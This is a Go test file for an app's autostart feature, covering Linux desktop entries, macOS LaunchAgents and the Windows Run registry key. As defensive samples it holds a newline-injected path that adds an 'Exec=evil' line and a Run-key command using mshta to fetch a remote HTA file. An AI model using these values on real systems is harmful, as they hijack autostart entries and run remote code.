package startup

import (
	"encoding/xml"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/guard"
)

// memory is a place for the tests.
type memory struct{ content string }

func (m *memory) read() (string, error) { return m.content, nil }
func (m *memory) write(content string) error {
	m.content = content
	return nil
}
func (m *memory) remove() error {
	m.content = ""
	return nil
}

func TestOnAndOff(t *testing.T) {
	folder := t.TempDir()
	for system, s := range map[string]*Startup{
		"Linux":   onLinux("/usr/bin/oopsdex-app", filepath.Join(folder, "config")),
		"macOS":   onMacOS("/Applications/Oopsdex.app/Contents/MacOS/Oopsdex", folder),
		"Windows": onWindows(`C:\Users\Sara\AppData\Local\Programs\Oopsdex\Oopsdex.exe`, &memory{}),
	} {
		if s.On() {
			t.Errorf("%s: it is on, and nobody said yes", system)
		}
		if err := s.Set(false); err != nil {
			t.Errorf("%s: turning it off twice fails: %v", system, err)
		}
		if err := s.Set(true); err != nil || !s.On() {
			t.Errorf("%s: it isn't on: %v", system, err)
		}
		if err := s.Set(false); err != nil || s.On() {
			t.Errorf("%s: it is still on: %v", system, err)
		}
		if left, err := s.place.read(); err != nil || left != "" {
			t.Errorf("%s: something is left: %q, %v", system, left, err)
		}
	}
}

// switchable is a place like the one of Windows, where somebody can turn the entry off in the Task Manager.
type switchable struct {
	memory
	isOff bool
}

func (s *switchable) off() bool { return s.isOff }
func (s *switchable) turnOn() error {
	s.isOff = false
	return nil
}

func TestTurnedOffInWindows(t *testing.T) {
	const program = `C:\Users\Sara\AppData\Local\Programs\Oopsdex\Oopsdex.exe`
	place := &switchable{}
	s := onWindows(program, place)
	if err := s.Set(true); err != nil || !s.On() {
		t.Fatalf("it isn't on: %v", err)
	}
	place.isOff = true
	if s.On() || !s.Has() {
		t.Errorf("Windows doesn't start it, but the entry is there: on %v, has %v", s.On(), s.Has())
	}
	after := onWindows(`C:\new\Oopsdex.exe`, place)
	if err := after.Follow(program); err != nil || !after.Has() || after.On() || !place.isOff {
		t.Errorf("only a person turns it on again: %v", err)
	}
	if err := after.Set(true); err != nil || !after.On() || place.isOff {
		t.Errorf("it isn't on again: %v", err)
	}
}

func TestDesktopEntry(t *testing.T) {
	s := onLinux("/home/sara/My Apps/R&D $new/Oopsdex.AppImage", "/home/sara/.config")
	got, err := s.content(s.program)
	if err != nil {
		t.Fatal(err)
	}
	for _, line := range []string{
		`TryExec=/home/sara/My Apps/R&D $new/Oopsdex.AppImage`,
		`Exec="/home/sara/My Apps/R&D \\$new/Oopsdex.AppImage" --hidden`,
	} {
		if !strings.Contains(got, "\n"+line+"\n") {
			t.Errorf("%s is missing in:\n%s", line, got)
		}
	}
	if simple := desktopCommand("/usr/bin/oopsdex-app"); simple != "/usr/bin/oopsdex-app --hidden" {
		t.Errorf("got %s", simple)
	}
	// Otherwise a folder could add its own command to the file.
	if _, err := s.content("/home/sara/a\nExec=evil/oopsdex-app"); err == nil {
		t.Error("a new line in the path gives no error")
	}
	// Tried with "gio launch" and with the generator of systemd: they start another file, or nothing.
	for _, folder := range []string{"100% new", `a\b`} {
		s := onLinux("/home/sara/"+folder+"/Oopsdex.AppImage", t.TempDir())
		var advice Advice
		if err := s.Set(true); !errors.As(err, &advice) || s.On() {
			t.Errorf("%s: got %v, and it is on: %v", folder, err, s.On())
		}
	}
}

func TestLaunchAgent(t *testing.T) {
	text, err := launchAgent("/Applications/R&D <1>/Oopsdex.app/Contents/MacOS/Oopsdex")
	if err != nil {
		t.Fatal(err)
	}
	var plist struct {
		Keys    []string `xml:"dict>key"`
		Command []string `xml:"dict>array>string"`
	}
	if err := xml.Unmarshal([]byte(text), &plist); err != nil {
		t.Fatal(err)
	}
	if len(plist.Command) != 2 || plist.Command[0] != "/Applications/R&D <1>/Oopsdex.app/Contents/MacOS/Oopsdex" || plist.Command[1] != Hidden {
		t.Errorf("got %q", plist.Command)
	}
	if !strings.Contains(strings.Join(plist.Keys, " "), "RunAtLoad") {
		t.Errorf("it doesn't start: %q", plist.Keys)
	}
	for _, gone := range []string{"/Volumes/Oopsdex/Oopsdex.app/Contents/MacOS/Oopsdex", "/private/var/folders/x/AppTranslocation/y/d/Oopsdex.app/Contents/MacOS/Oopsdex"} {
		if s := onMacOS(gone, t.TempDir()); s.Set(true) == nil || s.On() {
			t.Errorf("%s is gone after a restart", gone)
		}
	}
}

func TestRunValue(t *testing.T) {
	registry := &memory{}
	s := onWindows(`C:\Users\Sara Ali\AppData\Local\Programs\Oopsdex\Oopsdex.exe`, registry)
	if err := s.Set(true); err != nil {
		t.Fatal(err)
	}
	if want := `"C:\Users\Sara Ali\AppData\Local\Programs\Oopsdex\Oopsdex.exe" --hidden`; registry.content != want {
		t.Errorf("got %s, want %s", registry.content, want)
	}
}

func TestMine(t *testing.T) {
	const program = `C:\Oopsdex\Oopsdex.exe`
	s := onWindows(program, &memory{})
	mine := guard.Start{Name: "Oopsdex", Command: `"` + program + `" --hidden`, From: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`}
	if !s.Mine(mine) {
		t.Error("it doesn't know its own entry")
	}
	for what, change := range map[string]func(*guard.Start){
		"another command": func(s *guard.Start) { s.Command = `mshta https://203.0.113.24/a.hta` },
		"another place":   func(s *guard.Start) { s.From = `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` },
		"another name":    func(s *guard.Start) { s.Name = "Update" },
	} {
		other := mine
		change(&other)
		if s.Mine(other) {
			t.Errorf("%s with the same rest counts as its own", what)
		}
	}
}

func TestFollow(t *testing.T) {
	folder := filepath.ToSlash(t.TempDir()) // a path on Linux never has \, also when this test runs on Windows
	old, program := folder+"/Oopsdex-1.AppImage", folder+"/Oopsdex-2.AppImage"
	os.WriteFile(old, nil, 0o755)
	os.WriteFile(program, nil, 0o755)
	before := onLinux(old, folder)
	if err := before.Set(true); err != nil {
		t.Fatal(err)
	}
	now := onLinux(program, folder)
	if err := now.Follow(old); err != nil || now.On() || !before.On() {
		t.Errorf("the old file is still there, so its entry must stay: %v", err)
	}
	os.Remove(old)
	if err := now.Follow(""); err != nil || now.On() {
		t.Errorf("nobody said yes to it: %v", err)
	}
	if err := now.Follow(old); err != nil || !now.On() {
		t.Errorf("the entry still starts the old file: %v", err)
	}
	const foreign = "[Desktop Entry]\nExec=/usr/bin/other\n"
	if err := now.place.write(foreign); err != nil {
		t.Fatal(err)
	}
	if err := onLinux("/new", folder).Follow(program + "-gone"); err != nil {
		t.Error(err)
	}
	if got, _ := now.place.read(); got != foreign {
		t.Errorf("it changed an entry that isn't its own: %s", got)
	}
}

func TestProgram(t *testing.T) {
	real, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("APPIMAGE", "/home/sara/Oopsdex.AppImage")
	t.Setenv("APPDIR", filepath.Dir(real))
	want := "/home/sara/Oopsdex.AppImage"
	if filepath.Separator != '/' {
		want = real // there are no AppImages on Windows
	}
	if got, err := Program(); err != nil || got != want {
		t.Errorf("in an AppImage: got %s and %v, want %s", got, err, want)
	}
	t.Setenv("APPDIR", "/tmp/.mount_OtherAb12")
	if got, err := Program(); err != nil || got != real {
		t.Errorf("started by another AppImage: got %s and %v, want %s", got, err, real)
	}
}
